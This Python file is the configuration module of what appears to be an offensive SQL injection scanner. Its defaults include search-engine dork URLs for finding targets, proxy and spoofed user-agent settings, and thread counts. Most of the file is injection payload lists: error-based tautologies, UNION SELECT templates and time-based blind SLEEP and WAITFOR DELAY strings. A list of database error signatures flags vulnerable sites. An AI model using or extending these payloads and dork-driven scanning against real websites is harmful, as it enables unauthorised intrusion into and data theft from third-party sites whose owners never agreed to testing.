#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
Config — JSON-backed configuration manager.

On first run a config.json is written to the tool directory with sensible
defaults.  Users can edit it directly to add proxies, change thread counts,
add custom payloads, etc.
"""

import json
import os


class Config:
    """Loads, stores, and persists configuration as a JSON file."""

    def __init__(self, config_file: str):
        self.config_file = config_file
        self.config = self._defaults()
        if os.path.exists(config_file):
            self._load()
        else:
            self._save()

    # ------------------------------------------------------------------

    @staticmethod
    def _defaults() -> dict:
        return {
            "threads": 10,
            "timeout": 20,
            "blind_sleep_time": 5,
            "user_agent": (
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                "AppleWebKit/537.36 (KHTML, like Gecko) "
                "Chrome/124.0.0.0 Safari/537.36"
            ),
            "proxies": [],
            "dork_page_limit": 5,
            "search_engines": {
                "google":     "https://www.google.com/search?q={dork}&start={page}",
                "bing":       "https://www.bing.com/search?q={dork}&first={page}",
                "duckduckgo": "https://duckduckgo.com/html/?q={dork}&s={page}",
            },
            "sql_payloads": {
                "error_based": [
                    "'",
                    '"',
                    "'--",
                    '"--',
                    "' OR '1'='1",
                    '" OR "1"="1"',
                    "' AND 1=1--",
                    "' AND 1=2--",
                    "1 AND 1=1",
                    "1 AND 1=2",
                    "' ORDER BY 1--",
                    "' ORDER BY 100--",
                ],
                "union_based": [
                    "' UNION SELECT {columns}-- -",
                    "-1 UNION SELECT {columns}-- -",
                ],
                "blind_based": [
                    "' AND SLEEP({sleep_time})-- -",
                    '" AND SLEEP({sleep_time})-- -',
                    " AND SLEEP({sleep_time})",
                    "1; WAITFOR DELAY '0:0:{sleep_time}'-- -",
                ],
            },
            "error_patterns": [
                "you have an error in your sql syntax",
                "warning: mysql",
                "unclosed quotation mark",
                "quoted string not properly terminated",
                "supplied argument is not a valid mysql",
                "microsoft ole db provider for odbc drivers",
                "odbc microsoft access driver",
                "ora-01756",
                "pg::syntaxerror",
                "syntax error at or near",
                "invalid query",
                "sql syntax",
                "mysql_fetch",
                "mysql_num_rows",
                "mysql_result",
                "division by zero",
            ],
        }

    def _load(self):
        with open(self.config_file, "r", encoding="utf-8") as fh:
            self.config.update(json.load(fh))

    def _save(self):
        with open(self.config_file, "w", encoding="utf-8") as fh:
            json.dump(self.config, fh, indent=4)

    def get(self, key: str, default=None):
        return self.config.get(key, default)

    def set(self, key: str, value):
        self.config[key] = value
        self._save()
